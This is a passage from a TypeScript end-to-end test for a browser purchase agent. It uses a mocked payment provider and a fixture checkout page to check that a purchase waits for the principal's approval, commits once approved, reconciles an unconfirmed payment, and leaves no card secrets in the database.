      cancelAuthorization: vi.fn(async () => ({ ok: true as const, status: 'cancelled' as const })),
    };
    registerBrowserPaymentProvider(hostCardProvider);

    fixture.serve(
      'https://shop.example/e2e/host-card',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="f">
        <h2>Your order</h2>
        <p>Monitor Stand × 1</p>
        <p>Order total $35.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <label>Card number <input id="cc" autocomplete="cc-number" /></label>
        <label>Expiry <input id="exp" autocomplete="cc-exp" /></label>
        <label>CVC <input id="cvc" autocomplete="cc-csc" /></label>
        <button id="pay" type="button">Pay $35.00</button>
      </form>
      <div id="done"></div>
      <script>
        document.getElementById('pay').addEventListener('click', () => {
          const cc = document.getElementById('cc').value;
          if (cc.replace(/\\D/g, '').length === 16) {
            document.getElementById('done').innerHTML = '<h2>Order confirmed</h2><p>Order #HOSTCARD-771</p>';
          }
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/host-card', 'req-nav-hc');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $35.00');

    // Step 1: purchase creates PURCHASE_APPROVAL card and holds host_card intent in awaiting_approval (external_request_id = NULL).
    const first = await executeBrowserPurchase(await makeContext('req-hc-1'), { operation: 'commit', target: payRef });
    expect(first).toMatchObject({ status: 'awaiting_principal' });
    expect(createAuth).not.toHaveBeenCalled();

    const approvalRow = await getDb().get<{ approval_id: string }>(
      'SELECT approval_id FROM pending_approvals WHERE action = ?',
      PURCHASE_APPROVAL,
    );
    expect(approvalRow?.approval_id).toBeTruthy();

    // Step 2: principal approves PURCHASE_APPROVAL card -> creates live authority & promotes intent to approved_ready.
    await handleApprovalsResponse({
      questionId: approvalRow!.approval_id,
      value: 'approve',
      userId: 'users/principal',
      channelType: 'gchat',
      platformId: 'spaces/dm-principal',
      threadId: null,
    });
    const liveAuthority = await new PurchaseAuthorityStore(getDb()).liveForJob(job.id);
    expect(liveAuthority?.payment_intent_id).toBeTruthy();

    // Step 3: executeAuthorizedPurchase runs createAuthorization (external_request_id === null) -> issueCredential -> fill -> commit!
    const committed = await executeAuthorizedPurchase(await makeContext('req-hc-commit'), liveAuthority!.id);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'HOSTCARD-771' });
    expect(createAuth).toHaveBeenCalledTimes(1);
    expect(issueCred).toHaveBeenCalledWith('hc_sr_1', 'card');
    expect((await new PaymentIntentStore(getDb()).get(liveAuthority!.payment_intent_id!))?.state).toBe('committed');

    // Step 4: Verify reconcilePurchaseAttempt reconciles a linked unconfirmed payment intent on page proof.
    await getDb().run(
      "UPDATE gws_ea_browser_payment_intents SET state = 'unconfirmed' WHERE id = ?",
      liveAuthority!.payment_intent_id!,
    );
    await getDb().run(
      'UPDATE gws_ea_browser_purchase_attempts SET resolution = NULL, resolution_source = NULL, evidence_json = NULL, reconciled_at = NULL, merchant_record_id = NULL, merchant_account = NULL, unconfirmed_at = ? WHERE id = ?',
      new Date().toISOString(),
      liveAuthority!.attempt_id,
    );
    await getDb().run("UPDATE gws_ea_browser_authorities SET state = 'unknown' WHERE id = ?", liveAuthority!.id);
    const reconciled = await reconcilePurchaseAttempt(
      liveAuthority!.attempt_id,
      page,
      new PurchaseAuthorityStore(getDb()),
      makeFakeQueue(),
    );
    expect(reconciled).toMatchObject({ status: 'confirmed_placed', order_number: 'HOSTCARD-771' });
    expect((await new PaymentIntentStore(getDb()).get(liveAuthority!.payment_intent_id!))?.state).toBe('committed');
    await assertNoSecretInDb([pan, cvc]);
  }, 30_000);
});
